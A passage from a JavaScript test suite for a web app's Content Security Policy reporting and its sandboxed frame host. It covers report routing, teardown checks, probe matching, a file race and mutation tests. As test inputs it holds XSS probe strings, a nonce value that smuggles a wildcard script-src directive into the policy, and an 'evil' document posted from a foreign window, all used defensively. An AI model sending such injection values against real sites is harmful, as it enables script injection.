  ok(x.status === 204 && xs === 204 && other.status === 401, 'POST /api/csp-report passes the sign-in gate with no cookie — a sandboxed frame\'s (Origin null, cross-site) too; any other route without the cookie ⇒ 401', { x: x.status, xs, other: other.status });
  await new Promise((c) => srv.close(c));
}

// ── ⑥ THE CHROME SUITES' TEARDOWN ──
console.log('⑥ the chrome suites\' teardown — a report at the end of a suite FAILS it');
{
  const dir = path.join(ROOT, 'suite'); fs.mkdirSync(dir, { recursive: true });
  const child = (name, scratchMjs, plant) => {
    const f = path.join(dir, name);
    fs.writeFileSync(f, `const S = await import(${JSON.stringify(scratchMjs)});\n`
      + `const file = process.env[S.CSP_REPORTS_ENV || 'VIBESPACE_CSP_REPORTS_FILE'];\n`
      + (plant ? `const fs = await import('node:fs'); const path = await import('node:path'); fs.mkdirSync(path.dirname(file), { recursive: true }); fs.appendFileSync(file, JSON.stringify({ directive: 'img-src', blocked: 'https://planted.example' }) + '\\n');\n` : '')
      + `console.log('FILE ' + file); console.log('ALL PASS (1)'); process.exit(0);\n`);
    const r = spawnSync(process.execPath, [f], { encoding: 'utf8', env: { ...process.env, VIBESPACE_CSP_REPORTS_FILE: '' } });
    const file = (/^FILE (\/tmp\/vs-csp-reports-\d+(?:-[A-Za-z0-9]{6})?\/csp-reports\.jsonl)$/m.exec(r.stdout) || [])[1];   // B-d8e3: beside a leftover, a fresh suffix
    if (file) fs.rmSync(path.dirname(file), { recursive: true, force: true }); // the mutant child's hook never removes it
    return { rc: r.status, out: r.stdout + r.stderr };
  };
  const SCR = path.join(REPO, 'scripts', 'scratch.mjs');
  const red = child('test-csp-child-red.mjs', SCR, true), green = child('test-csp-child-green.mjs', SCR, false);
  ok(red.rc === 1 && gateOf(/CSP: the app page reported 1/.test(red.out)) && verdictOf(/planted\.example/.test(red.out)), 'a suite whose hub got a report ⇒ exit 1, the report printed (after its own ALL PASS)', red);
  ok(green.rc === 0, 'a suite with no report ⇒ exit 0', green);
  const src = readRepo('scripts/scratch.mjs');
  const cut = "if (CSP_REPORTS_FILE) { process.env[CSP_REPORTS_ENV] = CSP_REPORTS_FILE; process.on('exit', cspReportsAtExit); }";
  ok(verdictOf(src.includes(cut)), 'the mutant anchor (the exit hook) is in scripts/scratch.mjs');
  const mut = path.join(dir, 'scratch-mutant.mjs');
  fs.writeFileSync(mut, editAnchor(src, cut, "if (CSP_REPORTS_FILE) { process.env[CSP_REPORTS_ENV] = CSP_REPORTS_FILE; }", "scripts/scratch.mjs").replace(/from '\.\//g, `from '${path.join(REPO, 'scripts')}/`).replace(/require\('\.\.\//g, `require('${REPO}/`));
  const m = child('test-csp-child-mutant.mjs', mut, true);
  ok(m.rc === 0, 'MUTANT (the exit check cut) ⇒ RED: the reported suite passes', m);
}

// ── ⑥b THE TEARDOWN SAYS WHAT WAS REPORTED (lane chrome-156-drift) ──
console.log('⑥b the teardown\'s words: the sample, where the code ran, the Chrome 156 handler rule');
{
  const runner = { at: 'x', directive: 'script-src-attr', blocked: 'inline', source: '', line: 1, column: 101, document: 'http://127.0.0.1:1/', disposition: 'report', sample: 'window.__xss=1' };
  const w = cspWhat(JSON.stringify(runner));
  ok(gateOf(w.includes('«window.__xss=1»')) && gateOf(/NO URL at 1:101/.test(w)) && gateOf(/SUITE evaluated over CDP/.test(w)) && gateOf(/Chrome 156/.test(w)) && verdictOf(/blank tab/.test(w)), 'the runner\'s line (script-src-attr inline, no source, 1:101) now reads: the handler «window.__xss=1», code with NO URL = the suite\'s own Runtime.evaluate, the Chrome 156 rule and where a markup control belongs', w);
  const bundle = cspWhat({ ...runner, source: 'http://127.0.0.1:1/dist/app.js', line: 2, column: 18545, sample: undefined });
  ok(gateOf(/code in http:\/\/127\.0\.0\.1:1\/dist\/app\.js at 2:18545/.test(bundle)) && verdictOf(/no sample/.test(bundle)), 'a line from the bundle names the file and position, and says when no sample was kept', bundle);
  ok(gateOf(/^img-src https:\/\/cdn\.example\.net\/a — https:\/\/cdn\.example\.net\/a,/.test(cspWhat({ directive: 'img-src', blocked: 'https://cdn.example.net/a', source: '', line: null, column: null, document: 'about' }))) && cspWhat('not json') === 'an unreadable line', 'a non-script line names what was blocked; an unreadable line says so');
}

// ── ⑥c A SANITIZER LINE IS PRINTED, NEVER A FAILURE (lane chrome-156-followups) ──
console.log('⑥c the teardown: a line of the sanitizer\'s parse is printed and the suite passes; any other line still fails it');
{
  const dir = path.join(ROOT, 'suite6c'); fs.mkdirSync(dir, { recursive: true });
  const SCR = path.join(REPO, 'scripts', 'scratch.mjs');
  const LINE = { at: 'x', directive: 'script-src-attr', blocked: 'inline', source: 'http://127.0.0.1:1/bundle.js', line: 127564, column: 35, document: 'http://127.0.0.1:1/', disposition: 'report', sample: 'window.__pwned=14', kind: C.KIND_SANITIZER };
  const child = (name, lines) => {
    const f = path.join(dir, name);
    fs.writeFileSync(f, `const S = await import(${JSON.stringify(SCR)});\n`
      + `const file = process.env[S.CSP_REPORTS_ENV];\n`
      + `const fs = await import('node:fs'); const path = await import('node:path'); fs.mkdirSync(path.dirname(file), { recursive: true });\n`
      + `for (const l of ${JSON.stringify(lines)}) fs.appendFileSync(file, JSON.stringify(l) + '\\n');\n`
      + `console.log('ALL PASS (1)'); process.exit(0);\n`);
    const r = spawnSync(process.execPath, [f], { encoding: 'utf8', env: { ...process.env, VIBESPACE_CSP_REPORTS_FILE: '' } });
    return { rc: r.status, out: r.stdout + r.stderr };
  };
  const only = child('test-csp-child-sanitizer.mjs', [LINE]);
  ok(only.rc === 0 && gateOf(/CSP: 1 line\(s\) of the sanitizer's parse — not a gap in the policy/.test(only.out)) && gateOf(/«window\.__pwned=14»/.test(only.out)) && verdictOf(/SANITIZER's parse/.test(only.out)), 'a suite whose file holds ONLY a sanitizer-parse line ⇒ exit 0, the line printed with its words', only);
  const both = child('test-csp-child-sanitizer-red.mjs', [LINE, { ...LINE, kind: undefined, line: 9, sample: 'window.__x=1' }]);
  ok(both.rc === 1 && verdictOf(/CSP: the app page reported 1 thing/.test(both.out)), '…and one more line WITHOUT the kind ⇒ exit 1, that one counted (the policy is complete only when nothing else was reported)', both);
  ok(gateOf(cspSanitizerLine(JSON.stringify(LINE))) && !cspSanitizerLine(JSON.stringify({ ...LINE, kind: undefined })) && !cspSanitizerLine('not json'), 'cspSanitizerLine: the kind, read off the line');
}

// ── ⑥d A SUITE'S OWN PROBE IS EXPECTED BY ITS PAYLOAD, NEVER COUNTED (lane ci-mirror-hygiene, 2.369.362 — the .361 mirror's
// Chrome 156 counted test-chat-mermaid-chrome's own XSS probe as the app's report) ──
console.log('⑥d a suite\'s own probe: its report is taken by its payload (takeProbeCspReport); any other line still fails the suite');
{
  const dir = path.join(ROOT, 'suite6d'); fs.mkdirSync(dir, { recursive: true });
  const SCR = path.join(REPO, 'scripts', 'scratch.mjs'), O = 'http://127.0.0.1:1';
  const KEY = { directive: 'script-src-attr', blocked: 'inline', sample: 'window.__pwned=1', source: `${O}/mermaid.js`, document: `${O}/` };
  const PROBE = { at: 'x', ...KEY, line: 2, column: 10038, disposition: 'report', noticed: true };
  const SAN = (({ noticed, ...l }) => ({ ...l, kind: 'sanitizer-parse' }))(PROBE); // the hub's verdict since csp-mermaid-sites
  const child = (name, lines, key = KEY, scr = SCR, judge = null) => {
    const f = path.join(dir, name);
    fs.writeFileSync(f, `const S = await import(${JSON.stringify(scr)});\n`
      + `const file = process.env[S.CSP_REPORTS_ENV];\n`
      + `const fs = await import('node:fs'); const path = await import('node:path'); fs.mkdirSync(path.dirname(file), { recursive: true });\n`
      + `for (const l of ${JSON.stringify(lines)}) fs.appendFileSync(file, JSON.stringify(l) + '\\n');\n`
      + `try { const t = await S.takeProbeCspReport(${JSON.stringify(key)}); console.log('TAKE ' + JSON.stringify({ n: t.taken.length, ok: t.ok, kind: t.kind, noticed: t.noticed, samples: t.taken.map((r) => r.sample) }));`
      + (judge ? ` const f = S.probeVerdictFault(t, ${JSON.stringify(judge)}); if (f) { console.log('FAULT ' + f); process.exit(1); }` : '') + ` } catch (e) { console.log('THREW ' + e.message); }\n`
      + `console.log('ALL PASS (1)'); process.exit(0);\n`);
    const r = spawnSync(process.execPath, [f], { encoding: 'utf8', env: { ...process.env, VIBESPACE_CSP_REPORTS_FILE: '' } });
    const take = (/^TAKE (.+)$/m.exec(r.stdout) || [])[1];
    return { rc: r.status, take: take ? JSON.parse(take) : null, threw: (/^THREW (.+)$/m.exec(r.stdout) || [])[1] || null, fault: (/^FAULT (.+)$/m.exec(r.stdout) || [])[1] || null, out: r.stdout + r.stderr };
  };
  const Z = { sanitizer: { lines: 0 }, app: { lines: 0 } }, S1 = { sanitizer: { lines: 1 }, app: { lines: 0 } };
  const J156 = { major: 156, forYou: [], count: { before: Z, after: S1 } }, J154 = { major: 154, forYou: [], count: { before: Z, after: Z } };
  const p156 = child('test-csp-child-probe-156.mjs', [SAN], KEY, SCR, J156), p154 = child('test-csp-child-probe-154.mjs', [], KEY, SCR, J154);
  ok(p156.rc === 0 && p156.take?.n === 1 && gateOf(p156.take.ok) && p156.take.kind === 'sanitizer-parse' && p156.take.noticed === false && !p156.fault && !/CSP: the app page reported/.test(p156.out), 'a browser that reports the probe\'s dropped handler (Chrome 156): its ONE line is taken by the payload, THE HUB\'S VERDICT the sanitizer\'s (kind sanitizer-parse, no notice, For you empty, the count +1) — the suite passes', p156);
  ok(p154.rc === 0 && p154.take?.n === 0 && gateOf(p154.take.ok) && !p154.fault, 'a browser that reports nothing (Chrome 154): nothing taken, nothing counted, ok — the leg is never skipped by a version', p154);
  // THE r1 PIN, TURNED (lane csp-mermaid-sites r2 — it said a NOTICED probe line passes): the hub filed the probe's report as
  // the app page's, on a tree whose table names /mermaid.js ⇒ RED by name — the verdict, the notice, For you, the count
  const pn = child('test-csp-child-probe-156-noticed.mjs', [PROBE], KEY, SCR, { major: 156, forYou: [{ text: 'The page security policy would block script-src-attr: inline', status: 'open' }], count: { before: Z, after: { sanitizer: { lines: 0 }, app: { lines: 1 } } } });
  ok(pn.rc === 1 && pn.take?.n === 1 && pn.take.noticed === true && gateOf(/the hub judged the probe's report the APP page's \(kind none\)/.test(pn.fault || '')) && gateOf(/\/mermaid\.js is in app-csp PARSE_SCRIPTS/.test(pn.fault || '')) && gateOf(/filed a For-you notice/.test(pn.fault || '')) && gateOf(/For you holds 1 page-security notice/.test(pn.fault || '')) && gateOf(/sanitizer \+0 \/ app page \+1/.test(pn.fault || '')) && verdictOf(C.PARSE_SCRIPTS.includes('/mermaid.js')),
    'the probe\'s line NOTICED (the hub judged it the app page\'s) on a tree with the table ⇒ RED by name: «' + (pn.fault || '').slice(0, 160) + '…»', pn.fault || pn);
  const { probeVerdictFault } = await import(SCR);
  const V = (taken, o) => (typeof probeVerdictFault !== 'function' ? 'scratch.mjs has no probeVerdictFault' : probeVerdictFault({ taken, ok: taken.length <= 1, kind: taken[0] ? taken[0].kind || null : null, noticed: !!(taken[0] && taken[0].noticed) }, o));
  ok(gateOf(/arrived \(want exactly 1\)/.test(V([], J156))) && gateOf(/reports no dropped inline handler, yet 1/.test(V([SAN], J154))) && gateOf(/moved sanitizer \+0 \/ app page \+0 \(want \+1 \/ \+0\)/.test(V([SAN], { ...J156, count: { before: Z, after: Z } }))) && !V([SAN], J156) && !V([], J154),
    'probeVerdictFault: Chrome 156 with no probe line, 154 with one, the count not +1 ⇒ each named; the sanitizer\'s line on 156 and none on 154 ⇒ \'\'');
  const near = [{ ...PROBE, sample: 'window.__pwned=2', line: 3 }, { ...PROBE, source: `${O}/bundle.js`, line: 4 }, { ...PROBE, document: 'about', line: 5 }];
  const other = child('test-csp-child-probe-other.mjs', [PROBE, ...near]);
  ok(other.rc === 1 && other.take?.n === 1 && gateOf(/CSP: the app page reported 3 thing/.test(other.out)) && gateOf(/«window\.__pwned=2»/.test(other.out)) && verdictOf(/code in http:\/\/127\.0\.0\.1:1\/bundle\.js/.test(other.out)),
    'a line that differs in ANY field (another payload, another source, another document) is not taken: the teardown names all 3 and the suite fails', other);
  const two = child('test-csp-child-probe-two.mjs', [PROBE, { ...PROBE, line: 7 }]);
  ok(two.take?.n === 2 && two.take.ok === false, 'two lines of the same payload ⇒ ok false (the probe is EXACTLY one)', two.take);
  const partial = Object.fromEntries(Object.entries(KEY).filter(([k]) => k !== 'sample'));
  const wide = child('test-csp-child-probe-partial.mjs', [PROBE], partial);
  ok(gateOf(/^takeProbeCspReport: the key names no sample/.test(wide.threw || '')) && wide.rc === 1, 'a key that names no sample throws — and the probe\'s line, untaken, fails the suite', wide);
  // MUTANT: the door keyed by directive + blocked alone ⇒ every near miss is taken and the suite passes (RED)
  const src = readRepo('scripts/scratch.mjs'), anchor = '(r) => PROBE_KEY_FIELDS.every((k) => r[k] === key[k])';
  ok(verdictOf(src.includes(anchor)), 'the mutant anchor (the five-field match) is in scripts/scratch.mjs');
  const mut = path.join(dir, 'scratch-mutant.mjs');
  fs.writeFileSync(mut, editAnchor(src, anchor, '(r) => r.directive === key.directive && r.blocked === key.blocked', "scripts/scratch.mjs").replace(/from '\.\//g, `from '${path.join(REPO, 'scripts')}/`).replace(/require\('\.\.\//g, `require('${REPO}/`));
  const m = child('test-csp-child-probe-mutant.mjs', [PROBE, ...near], KEY, mut);
  ok(m.rc === 0 && m.take?.n === 4, 'MUTANT (keyed by directive + blocked alone) ⇒ RED: all 4 lines taken and the suite passes', m.take);
}

// ── ⑥e THE TAKE NEVER REWRITES THE HUB'S FILE (B-c327 — the take read the file, wrote the rest to a .take and renamed it
// over the file the hub appends to: a report appended between the read and the rename was LOST) ──
// The hub's append is placed IN the window, never raced for: the child wraps fs.readFileSync so the first read of its
// own report file appends one more line right after it (what the hub does, from its own process, at any moment).
console.log('⑥e the take never rewrites the hub\'s file: a report appended in the take\'s window stays (B-c327)');
{
  const dir = path.join(ROOT, 'suite6e'); fs.mkdirSync(dir, { recursive: true });
  const SCR = path.join(REPO, 'scripts', 'scratch.mjs');
  const child = (name, scr) => {
    const f = path.join(dir, name);
    fs.writeFileSync(f, `const S = await import(${JSON.stringify(scr)});\n`
      + `const fs = (await import('node:fs')).default; const path = await import('node:path');\n`
      + `const file = process.env[S.CSP_REPORTS_ENV]; fs.mkdirSync(path.dirname(file), { recursive: true });\n`
      + `const L = (n) => JSON.stringify({ at: 'x', directive: 'script-src-attr', blocked: 'inline', sample: 'window.__race=' + n, source: 'http://127.0.0.1:1/mermaid.js', document: 'http://127.0.0.1:1/', line: n, column: 1, kind: 'sanitizer-parse' });\n`
      + `fs.appendFileSync(file, L(1) + '\\n' + L(2) + '\\n');\n`
      + `const ino = fs.statSync(file).ino, real = fs.readFileSync; let armed = true;\n`
      + `fs.readFileSync = function (p, ...a) { const out = real.call(this, p, ...a); if (armed && p === file) { armed = false; fs.appendFileSync(file, L(3) + '\\n'); } return out; };\n`
      + `const hit = await S.takeCspReports((r) => r.sample === 'window.__race=1', { ms: 0 });\n`
      + `fs.readFileSync = real;\n`
      + `const sam = (ls) => ls.map((l) => JSON.parse(l).sample.slice(-1)).join('');\n`
      + `const raw = real(file, 'utf8').split('\\n').filter(Boolean);\n`
      + `const seen = typeof S.cspReportLines === 'function' ? S.cspReportLines() : raw;\n`
      + `console.log('RACE ' + JSON.stringify({ hit: hit.length, armed, raw: sam(raw), seen: sam(seen), again: (await S.takeCspReports((r) => r.sample === 'window.__race=1', { ms: 0 })).length, sameFile: fs.statSync(file).ino === ino }));\n`
      + `console.log('ALL PASS (1)'); process.exit(0);\n`);
    const r = spawnSync(process.execPath, [f], { encoding: 'utf8', env: { ...process.env, VIBESPACE_CSP_REPORTS_FILE: '' } });
    const race = (/^RACE (.+)$/m.exec(r.stdout) || [])[1];
    return { rc: r.status, race: race ? JSON.parse(race) : null, out: r.stdout + r.stderr };
  };
  const a = child('test-csp-child-take-race.mjs', SCR);
  ok(a.rc === 0 && a.race?.hit === 1 && a.race.armed === false && a.race.sameFile === true && a.race.raw === '123',
    'the take leaves the hub\'s file as the hub wrote it — the SAME file, and the line the hub appended in the take\'s window is still in it (raw «' + (a.race?.raw ?? '') + '»)', a);
  ok(a.race?.seen === '23' && a.race.again === 0 && verdictOf(/CSP: 2 line\(s\) of the sanitizer's parse/.test(a.out)),
    '…and the suite reads it: its view (cspReportLines, the teardown) holds the appended line and not the taken one, and a second take finds nothing to take', a.race);
  // MUTANT: the old take (read → write the rest to .take → rename over the file) ⇒ the appended line is LOST (RED)
  const src = readRepo('scripts/scratch.mjs'), anchor = "      lines.forEach((l, i) => { if (parsed[i] && match(parsed[i])) CSP_TAKEN.set(l, (CSP_TAKEN.get(l) || 0) + 1); });\n";
  ok(verdictOf(src.includes(anchor)), 'the mutant anchor (the take records what it took, in memory) is in scripts/scratch.mjs');
  const mut = path.join(dir, 'scratch-mutant-rewrite.mjs');
  fs.writeFileSync(mut, editAnchor(src, anchor, "      if (hit.length) { const keep = lines.filter((l, i) => !(parsed[i] && match(parsed[i]))); const tmp = CSP_REPORTS_FILE + '.take'; fs.writeFileSync(tmp, keep.length ? keep.join('\\n') + '\\n' : ''); fs.renameSync(tmp, CSP_REPORTS_FILE); }\n", "scripts/scratch.mjs")
    .replace(/from '\.\//g, `from '${path.join(REPO, 'scripts')}/`).replace(/require\('\.\.\//g, `require('${REPO}/`));
  const m = child('test-csp-child-take-race-mutant.mjs', mut);
  ok(gateOf(m.race) && m.race.hit === 1 && m.race.raw === '2' && m.race.seen === '2' && m.race.sameFile === false,
    'MUTANT (the old take: the rest written to .take and renamed over the file) ⇒ RED: the line the hub appended in the window is gone (raw «' + (m.race?.raw ?? '') + '»)', m.race || m);
}

// ── ⑦ THE FRAME HOST ──
console.log('⑦ the frame host — a frame the page makes gets its OWN policy, never the app page\'s (lane design-frame-host)');
{
  const FH = require(path.join(REPO, 'src/server/frame-host.js'));
  const MF = require(path.join(REPO, 'src/mail-frame.js'));
  const DCM = { FRAME_HOST: (/^export const FRAME_HOST = '([^']+)';$/m.exec(readRepo('src/lib/design-canvas-model.js')) || [])[1] };
  const hostLine = SRV.split('\n').find((l) => l.startsWith("require('./src/server/frame-host.js').register(app);"));
  ok(!!hostLine && SRV.indexOf('app.use(auth.middleware());') < SRV.indexOf(hostLine) && SRV.indexOf(hostLine) < SRV.indexOf("app.use(require('./src/server/static-public.js').create("), 'server.js registers the frame host behind the sign-in gate (a read like any other: the frame\'s navigation carries the cookie, measured)', hostLine);
  const dirs = (v) => new Map(String(v || '').split(';').map((x) => x.trim().split(/\s+/)).filter((a) => a[0]).map(([d, ...x]) => [d, x]));
  /** What a frame-host policy breaks: [] = it holds (always a sandbox, never a widening flag, no reporting). */
  const hostFails = (v) => {
    const d = dirs(v), out = [];
    if (!/^sandbox(\s|;)/.test(String(v || ''))) out.push('no sandbox first (opened top-level, the host would run at the app\'s origin)');
    if ((d.get('sandbox') || []).some((f) => /same-origin|top-navigation|popups|forms|downloads/.test(f))) out.push('a widening sandbox flag');
    if (d.has('report-uri') || d.has('report-to')) out.push('a frame policy reports');
    if (JSON.stringify(d.get('frame-ancestors') || null) !== JSON.stringify(["'self'"])) out.push('frame-ancestors is not \'self\'');
    return out;
  };
  const design = FH.policyFor({ kind: 'design' }), mail = FH.policyFor({ kind: 'mail', n: 'abc123' }), pics = FH.policyFor({ kind: 'mail', n: 'abc123', pictures: '1' });
  ok(design === "sandbox allow-scripts allow-modals; frame-ancestors 'self'" && hostFails(design).length === 0, 'design = a published page\'s rule: the sandbox (scripts; modals for print) and the ancestors — NO fetch or script directive, so the artboard\'s inline scripts, handlers, eval and https:// assets run as when published', design);
  ok(mail === `sandbox allow-scripts; ${MF.cspFor({ nonce: 'abc123', host: FH.HOST_HASH })}; frame-ancestors 'self'` && hostFails(mail).length === 0 && gateOf(pics.includes('img-src data: https:')) && !mail.includes('https:'), 'mail = the mail frame\'s own policy (cspFor: default-src \'none\', THIS address\'s nonce; https: pictures only after the press) + the host\'s script hash + the ancestors', mail);
  const hostile = FH.policyFor({ kind: 'mail', n: "x'; script-src * 'unsafe-inline" }), long = FH.policyFor({ kind: 'mail', n: 'z'.repeat(500) });
  const ss = dirs(hostile).get('script-src') || [];
  ok(ss.length === 2 && gateOf(/^'nonce-[A-Za-z0-9_-]*'$/.test(ss[0])) && ss[1] === FH.HOST_HASH && !hostile.includes('*') && (long.match(/'nonce-(z+)'/) || [])[1].length === FH.NONCE_MAX, 'a nonce from the address is its own alphabet and bounded — script-src stays ONE nonce + the host\'s hash (a quote, a `*`, a second source never ride in)', ss);
  ok(verdictOf([{}, { kind: 'Design' }, { kind: ['design', 'mail'] }, { kind: 'app' }].every((q) => FH.policyFor(q) === null)), 'any other kind (a missing one, a case variant, a repeated parameter) ⇒ no policy (404)');
  const scripts = [...FH.HOST_DOC.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((m) => m[1]);
  const crypto = require('node:crypto');
  ok(scripts.length === 1 && scripts[0] === FH.HOST_JS && FH.HOST_HASH === `'sha256-${crypto.createHash('sha256').update(scripts[0]).digest('base64')}'` && !/[<]/.test(FH.HOST_JS), 'the host document carries ONE inline script, and the mail header\'s hash IS that script\'s (it runs under the mail policy; nothing else inline does)');
  // the route, through server.js's own line and the REAL sign-in gate
  const dir = path.join(ROOT, 'fh-auth'); fs.mkdirSync(dir, { recursive: true });
  const auth = new Auth(dir, {}); auth.setPassword('pw-fh-81');
  const app = express(); app.use(auth.middleware()); auth.registerRoutes(app);
  new Function('app', 'require', hostLine)(app, (m) => require(m.startsWith('./') ? path.join(REPO, m) : m));
  const srv = await new Promise((r) => { const x = app.listen(0, '127.0.0.1', () => r(x)); });
  const port = srv.address().port;
  const cookie = 'vs_token=' + auth.issueToken('test-csp-report');
  const fget = (p, h = {}) => new Promise((resolve) => http.get({ host: '127.0.0.1', port, path: p, headers: { accept: 'text/html', ...h } }, (x) => { let d = ''; x.on('data', (c) => { d += c; }); x.on('end', () => resolve({ status: x.statusCode, headers: x.headers, text: d })); }));
  const rd = await fget('/frame-host?kind=design', { cookie }), rm = await fget('/frame-host?kind=mail&n=abc123&pictures=1', { cookie });
  ok(rd.status === 200 && rd.headers['content-security-policy'] === design && !rd.headers['content-security-policy-report-only'] && rd.text === FH.HOST_DOC && gateOf(/no-store/.test(rd.headers['cache-control'] || '')) && rd.headers['x-content-type-options'] === 'nosniff' && verdictOf(/^text\/html/.test(rd.headers['content-type'] || '')), 'GET /frame-host?kind=design: the host document, the design policy as a REAL header (never the app page\'s report-only one), no-store, nosniff', { status: rd.status, csp: rd.headers['content-security-policy'] });
  ok(rm.status === 200 && rm.headers['content-security-policy'] === pics && rm.text === FH.HOST_DOC, 'GET /frame-host?kind=mail&n=…&pictures=1: the same document, the mail policy with that nonce and https: pictures', rm.headers['content-security-policy']);
  const bad = await Promise.all(['/frame-host', '/frame-host?kind=app', '/frame-host?kind=design&kind=mail'].map((p) => fget(p, { cookie })));
  const anon = await fget('/frame-host?kind=design'), anonApi = await fget('/frame-host?kind=design', { accept: 'application/json' });
  ok(verdictOf(bad.every((r) => r.status === 404 && !r.headers['content-security-policy'])), 'no kind, another kind, a repeated kind ⇒ 404, no document', bad.map((r) => r.status));
  ok(anon.status === 302 && gateOf(/\/login$/.test(anon.headers.location || '')) && anonApi.status === 401 && !anon.headers['content-security-policy'], 'no cookie ⇒ the sign-in gate (a page load is sent to /login, a read is 401) — the host is no door', { anon: anon.status, api: anonApi.status });
  await new Promise((c) => srv.close(c));
  // the handshake — the client half (src/lib/frame-host.js) against the host's own script, in a fake DOM that keeps the browser's at-target order (capture listeners first — measured in Chrome by the lane's probe). Every ORDER of two writes:
  // scripts/test-frame-writes.mjs
  const fakeFrame = () => {
    const ls = [], sent = [];
    return { sent, src: '', led: [], get contentWindow() { const f = this; return f.win ||= { postMessage: (m, o) => sent.push([m, o]), location: { replace: (u) => f.led.push(u) } }; },
      addEventListener(type, fn, cap) { ls.push({ type, fn, cap: cap === true || !!(cap && cap.capture) }); }, dispatchEvent(e) { this.fire(e.type); },
      fire(type) { let stop = false; const e = { type, currentTarget: this, stopImmediatePropagation() { stop = true; } }; for (const l of [...ls.filter((x) => x.cap), ...ls.filter((x) => !x.cap)]) { if (l.type !== type) continue; l.fn(e); if (stop) break; } } };
  };
  const CLIENT = readRepo('src/lib/frame-host.js');
  const writerAt = (half) => { const ear = []; return { says: (f, m) => { for (const fn of ear) fn({ source: f.contentWindow, data: m }); }, writeFrame: new Function('window', 'location', `${half.replace(/^export /gm, '')}\nreturn writeFrame;`)({ addEventListener: (t, fn) => { if (t === 'message') ear.push(fn); } }, { href: 'https://vs.example/' }) }; };
  const markIn = (f) => (/^\/frame-host\?kind=design&w=([0-9a-f]{24})$/.exec(f.__frameAt) || [])[1] || '';
  const handshake = (W) => {
    const f = fakeFrame(); let callerLoads = 0;
    f.addEventListener('load', () => { callerLoads++; });   // the canvas's order: its listener first, the writer's later
    W.writeFrame(f, '<p>A</p>', DCM.FRAME_HOST);
    const mark = markIn(f), before = f.sent.length;
    W.says(f, { vsFrameReady: mark }); f.fire('load');        // the HOST asks, and has loaded
    const afterHost = { sent: f.sent.slice(), callerLoads };
    W.says(f, { vsFrameTaken: mark }); f.fire('load'); W.says(f, { vsFrameShown: mark });   // the WRITTEN document loaded
    const g = fakeFrame(); W.writeFrame(g, '<p>1</p>', DCM.FRAME_HOST); const one = markIn(g); W.writeFrame(g, '<p>2</p>', DCM.FRAME_HOST); W.says(g, { vsFrameReady: one }); const late = g.sent.length; W.says(g, { vsFrameReady: markIn(g) });
    return { mark, before, afterHost, callerLoads, sentAfter: f.sent.length, kept: f.__frameDoc, late, twice: g.sent, first: f.src === f.__frameAt, led: g.led[0] === `https://vs.example${g.__frameAt}` && g.src.includes(one) };
  };
  const h = handshake(writerAt(CLIENT));
  ok(h.mark.length === 24 && h.first && h.before === 0 && h.afterHost.sent.length === 1 && JSON.stringify(h.afterHost.sent[0]) === JSON.stringify([{ vsFrameDoc: 1, html: '<p>A</p>' }, '*']) && h.afterHost.callerLoads === 0, 'writeFrame: src = the builder\'s address with the mark of this write; the HOST asks by it and is handed the document once, and the caller\'s load listener never sees the host\'s load', h);
  ok(h.callerLoads === 1 && h.sentAfter === 1 && h.kept === '<p>A</p>' && h.late === 0 && h.led && h.twice.length === 1 && h.twice[0][0].html === '<p>2</p>', '…the WRITTEN document\'s load is the caller\'s, told once (nothing posted again); the element keeps the document (what srcdoc held); the second write leads the frame on by `replace`, which adds no step to the browser\'s Back; the host of the first is handed nothing, the second\'s the second', h);
  const cutStop = anchored(CLIENT, 'if (!e.currentTarget.__frameSays) e.stopImmediatePropagation();', '', 'the writer that keeps nothing');
  const hm = handshake(writerAt(cutStop));
  ok(cutStop !== CLIENT && hm.afterHost.callerLoads === 1, 'MUTANT (the writer without stopImmediatePropagation) ⇒ RED: the caller takes the host\'s load for its document\'s (the canvas would say its mode to an empty host)', hm.afterHost);
  const vm = require('node:vm');
  const host = (js, { framed = true, search = '?kind=design&w=0123456789abcdef01234567' } = {}) => {
    const ls = [], writes = [], said = [], parent = { tag: 'parent', postMessage: (m) => said.push(Object.entries(m).join()) };
    const win = { location: { search }, addEventListener: (t, fn) => { if (t === 'message') ls.push(fn); else if (t === 'load') win.load = fn; }, document: { open() { writes.push('open'); }, write(x) { writes.push(x); }, close() { writes.push('close'); } } };
    win.window = win; win.parent = framed ? parent : win; win.postMessage = (m) => said.push(Object.entries(m).join());
    vm.runInNewContext(js, win);
    const say = (source, data) => { for (const fn of ls) fn({ source, data }); };
    return { parent, writes, say, said, loads: () => win.load && win.load() };
  };
  const H = host(FH.HOST_JS);
  H.say({ tag: 'another-window' }, { vsFrameDoc: 1, html: '<p>evil</p>' });
  H.say(H.parent, { vsFrameDoc: '1', html: '<p>x</p>' }); H.say(H.parent, { vsFrameDoc: 1, html: {} });
  const none = H.writes.length;
  H.say(H.parent, h.afterHost.sent[0][0]); H.say(H.parent, { vsFrameDoc: 1, html: '<p>second</p>' });
  ok(none === 0 && JSON.stringify(H.writes) === JSON.stringify(['open', '<p>A</p>', 'close']), 'the host writes the document its PARENT posted (the writer\'s own message), ONCE — never another window\'s, never a malformed one, never a second', H.writes);
  H.loads(); const W24 = '0123456789abcdef01234567';
  ok(JSON.stringify(H.said) === JSON.stringify([`vsFrameReady,${W24}`, `vsFrameTaken,${W24}`, `vsFrameShown,${W24}`]), 'it asks by the mark in its own address, says that it has taken the document and, when that one has loaded, that it is shown', H.said);
  const U = host(FH.HOST_JS, { framed: false }); U.say(U.parent, { vsFrameDoc: 1, html: '<p>top</p>' });
  ok(U.writes.length === 0 && U.said.length === 0, 'opened top-level (its parent is itself) the host asks nobody and writes nothing');
  const noSource = anchored(FH.HOST_JS, 'e.source!==up', 'false', 'the host that asks no source');
  const HM = host(noSource); HM.say({ tag: 'another-window' }, { vsFrameDoc: 1, html: '<p>evil</p>' });
  ok(noSource !== FH.HOST_JS && verdictOf(HM.writes.includes('<p>evil</p>')), 'MUTANT (the host without its source check) ⇒ RED: another window\'s document is written', HM.writes);
  const FM = load(path.join(REPO, 'src/server/frame-host.js'), readRepo('src/server/frame-host.js').replace("return `sandbox allow-scripts allow-modals; ${ANCESTORS}`;", 'return ANCESTORS;'));
  ok(verdictOf(hostFails(FM.policyFor({ kind: 'design' })).some((x) => /no sandbox/.test(x))), 'MUTANT (the design kind without its sandbox) ⇒ RED: opened top-level the host would be the app\'s origin', FM.policyFor({ kind: 'design' }));
  // the exception list is empty, and the address lives where it may
  const S = await import(new URL('./scratch.mjs', import.meta.url).href);
